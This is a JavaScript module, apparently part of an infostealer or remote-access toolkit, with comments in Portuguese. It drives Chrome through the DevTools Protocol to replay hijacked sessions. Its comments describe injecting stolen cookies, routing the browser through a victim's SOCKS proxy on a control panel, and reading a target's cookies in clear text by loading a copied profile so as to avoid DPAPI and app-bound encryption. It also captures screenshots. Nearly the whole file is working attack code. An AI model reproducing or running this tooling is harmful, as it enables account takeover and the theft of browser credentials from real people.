// language: JavaScript (ESM), file: tools/cdp.mjs
// Cliente CDP minimo, sem dependencia nenhuma: abre um Chrome com proxy SOCKS do
// alvo, injeta cookies roubados e navega. Fecha o ciclo do replay de sessao.
//
//   const chrome = await launch({ proxy: 60674 });
//   await set_cookies(chrome, [{ name: 'sid', value: '...', domain: '.site.com' }]);
//   await goto(chrome, 'https://site.com');
//   await chrome.close();

import { spawn } from 'node:child_process';
import net from 'node:net';
import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

const CHROME_CANDIDATES = [
  'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe',
  'C:\\Program Files (x86)\\Google\\Chrome\\Application\\chrome.exe',
  'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe',
  'C:\\Program Files\\Microsoft\\Edge\\Application\\msedge.exe',
];

function find_browser() {
  for (const candidate of CHROME_CANDIDATES) {
    if (fs.existsSync(candidate)) return candidate;
  }
  throw new Error('chrome/edge nao encontrado');
}

function ws_connect(url) {
  return new Promise((resolve, reject) => {
    const parsed = new URL(url);
    const key = crypto.randomBytes(16).toString('base64');
    const socket = net.connect(Number(parsed.port), parsed.hostname, () => {
      socket.write(
        `GET ${parsed.pathname}${parsed.search} HTTP/1.1\r\n` +
          `Host: ${parsed.hostname}:${parsed.port}\r\n` +
          'Upgrade: websocket\r\nConnection: Upgrade\r\n' +
          `Sec-WebSocket-Key: ${key}\r\nSec-WebSocket-Version: 13\r\n\r\n`
      );
    });
    let buffer = Buffer.alloc(0);
    let handshaken = false;
    const handlers = [];
    socket.on('error', reject);
    socket.on('data', (chunk) => {
      try { on_data(chunk); } catch (error) { reject(error); }
    });
    function on_data(chunk) {
      buffer = Buffer.concat([buffer, chunk]);
      if (!handshaken) {
        const end = buffer.indexOf('\r\n\r\n');
        if (end < 0) return;
        const head = buffer.subarray(0, end).toString('latin1');
        if (!/ 101 /.test(head)) { reject(new Error('upgrade recusado')); return; }
        handshaken = true;
        buffer = buffer.subarray(end + 4);
        resolve({
          send(text) { socket.write(encode_frame(text)); },
          on(handler) { handlers.push(handler); },
          close() { try { socket.destroy(); } catch { /* ignora */ } },
        });
      }
      while (buffer.length >= 2) {
        const frame = decode_frame(buffer);
        if (!frame) break;
        buffer = buffer.subarray(frame.size);
        if (frame.opcode === 0x1) handlers.forEach((fn) => fn(frame.payload.toString('utf8')));
      }
    }
  });
}

function encode_frame(text) {
  const payload = Buffer.from(text, 'utf8');
  const mask = crypto.randomBytes(4);
  let header;
  if (payload.length < 126) {
    header = Buffer.alloc(2);
    header[1] = 0x80 | payload.length;
  } else if (payload.length < 65536) {
    header = Buffer.alloc(4);
    header[1] = 0x80 | 126;
    header.writeUInt16BE(payload.length, 2);
  } else {
    header = Buffer.alloc(10);
    header[1] = 0x80 | 127;
    header.writeBigUInt64BE(BigInt(payload.length), 2);
  }
  header[0] = 0x81;
  const masked = Buffer.alloc(payload.length);
  for (let i = 0; i < payload.length; i += 1) masked[i] = payload[i] ^ mask[i % 4];
  return Buffer.concat([header, mask, masked]);
}

function decode_frame(buffer) {
  const opcode = buffer[0] & 0x0f;
  const masked = (buffer[1] & 0x80) !== 0;
  let length = buffer[1] & 0x7f;
  let offset = 2;
  if (length === 126) {
    if (buffer.length < 4) return null;
    length = buffer.readUInt16BE(2);
    offset = 4;
  } else if (length === 127) {
    if (buffer.length < 10) return null;
    length = Number(buffer.readBigUInt64BE(2));
    offset = 10;
  }
  if (masked) offset += 4;
  if (buffer.length < offset + length) return null;
  return { opcode, payload: buffer.subarray(offset, offset + length), size: offset + length };
}

export async function launch(options = {}) {
  const port = options.port || 9222 + Math.floor(Math.random() * 500);
  const own_profile = !options.user_data_dir;
  const profile = options.user_data_dir || fs.mkdtempSync(path.join(os.tmpdir(), '2p-cdp-'));
  const args = [
    `--remote-debugging-port=${port}`,
    `--user-data-dir=${profile}`,
    '--no-first-run',
    '--no-default-browser-check',
    '--disable-features=Translate,OptimizationHints',
    options.headless === false ? '--start-maximized' : '--headless=new',
    '--window-size=1366,900',
  ];
  if (options.proxy) {
    // Chrome nao aceita usuario:senha em proxy SOCKS: por isso o listener por
    // alvo do painel (/api/client/proxy) nao pede autenticacao
    args.push(`--proxy-server=socks5://127.0.0.1:${options.proxy}`);
    args.push('--host-resolver-rules=MAP * ~NOTFOUND , EXCLUDE 127.0.0.1');
  }
  if (options.url) args.push(options.url);

  const child = spawn(find_browser(), args, { stdio: 'ignore', detached: false });
  await wait_version(port);
  // Network/Page so existem no target de PAGINA; o /json/version e o browser
  const page = await wait_page(port);
  const session = await ws_connect(page.webSocketDebuggerUrl);
  let next_id = 1;
  const pending = new Map();
  session.on((text) => {
    let message;
    try { message = JSON.parse(text); } catch { return; }
    if (message.id && pending.has(message.id)) {
      const entry = pending.get(message.id);
      pending.delete(message.id);
      message.error ? entry.reject(new Error(message.error.message)) : entry.resolve(message.result);
    }
  });
  const send = (method, params = {}) =>
    new Promise((resolve, reject) => {
      const id = next_id++;
      pending.set(id, { resolve, reject });
      session.send(JSON.stringify({ id, method, params }));
      setTimeout(() => {
        if (pending.has(id)) { pending.delete(id); reject(new Error('cdp timeout: ' + method)); }
      }, 20000);
    });

  return {
    port,
    profile,
    send,
    async close() {
      try { await send('Browser.close'); } catch { /* ignora */ }
      // espera o Chrome sair sozinho: matar antes do flush deixa o banco de
      // cookies vazio e a reabertura nao ve nada
      for (let i = 0; i < 40; i += 1) {
        if (child.exitCode !== null) break;
        await new Promise((r) => setTimeout(r, 100));
      }
      if (child.exitCode === null) { try { child.kill(); } catch { /* ignora */ } }
      session.close();
      // so apaga o perfil se fomos NOS que criamos: apagar um perfil copiado
      // do alvo era o que zerava a leitura de cookies na reabertura
      if (own_profile) {
        setTimeout(() => { try { fs.rmSync(profile, { recursive: true, force: true }); } catch { /* ignora */ } }, 1500);
      }
    },
  };
}

async function wait_page(port) {
  const deadline = Date.now() + 20000;
  while (Date.now() < deadline) {
    try {
      const response = await fetch(`http://127.0.0.1:${port}/json/list`);
      if (response.ok) {
        const targets = await response.json();
        const pages = targets.filter((item) => item.type === 'page' && item.webSocketDebuggerUrl);
        const page = pages.find((item) => String(item.url).startsWith('about:blank')) || pages[pages.length - 1];
        if (page) return page;
      }
    } catch { /* ainda subindo */ }
    await new Promise((r) => setTimeout(r, 250));
  }
  throw new Error('nenhuma pagina do chrome abriu o debugger');
}

async function wait_version(port) {
  const deadline = Date.now() + 25000;
  while (Date.now() < deadline) {
    try {
      const response = await fetch(`http://127.0.0.1:${port}/json/version`);
      if (response.ok) return await response.json();
    } catch { /* ainda subindo */ }
    await new Promise((r) => setTimeout(r, 300));
  }
  throw new Error('chrome nao abriu o debugger');
}

export async function set_cookies(chrome, cookies) {
  await chrome.send('Network.enable');
  let applied = 0;
  for (const cookie of cookies) {
    if (!cookie || !cookie.name || cookie.value === undefined) continue;
    const params = {
      name: cookie.name,
      value: String(cookie.value),
      domain: cookie.domain || undefined,
      path: cookie.path || '/',
      secure: cookie.secure !== false,
      httpOnly: Boolean(cookie.httpOnly),
    };
    try {
      const result = await chrome.send('Network.setCookie', params);
      if (result && result.success) applied += 1;
    } catch { /* cookie invalido: segue */ }
  }
  return applied;
}

export async function goto(chrome, url) {
  await chrome.send('Page.enable').catch(() => {});
  try {
    await chrome.send('Page.navigate', { url });
  } catch (error) {
    // alvo trocou de pagina: abre uma nova aba pelo endpoint HTTP e navega nela
    const opened = await fetch(`http://127.0.0.1:${chrome.port}/json/new?${encodeURIComponent(url)}`, { method: 'PUT' });
    if (!opened.ok) throw error;
    await new Promise((r) => setTimeout(r, 800));
  }
  return true;
}

export async function get_cookies(chrome) {
  // o proprio Chrome decifra: com o perfil dele carregado, devolve os cookies
  // em texto claro. Nao precisa de DPAPI, de GCM nem da app-bound key.
  await chrome.send('Network.enable');
  const result = await chrome.send('Network.getAllCookies');
  return (result && result.cookies) || [];
}

export async function screenshot(chrome) {
  const result = await chrome.send('Page.captureScreenshot', { format: 'jpeg', quality: 70 });
  return Buffer.from(result.data, 'base64');
}
